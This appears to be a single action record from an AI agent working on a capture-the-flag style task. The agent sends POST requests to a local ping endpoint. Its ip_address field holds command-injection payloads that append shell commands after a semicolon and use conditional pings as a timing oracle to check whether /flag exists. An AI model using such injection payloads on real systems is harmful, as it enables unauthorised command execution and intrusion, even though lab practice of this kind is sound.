# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_reason":"建立可控布尔 oracle 并探测 /flag 位置","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"concurrent":1,"form":{"ip_address":"{{params(p)}}"},"fuzztag":true,"max-body-size":512,"method":"POST","timeout":40,"url":"http://127.0.0.1:32946/ping","variables":{"p":["127.0.0.1;ping -c 1 127.0.0.1","127.0.0.1;ping -c 1 240.0.0.1","127.0.0.1;if [ -f /flag ]; then ping -c 1 240.0.0.1; fi","127.0.0.1;if [ -f /flag.txt ]; then ping -c 1 240.0.0.1; fi"]}},"identifier":"oracle_control"}
```

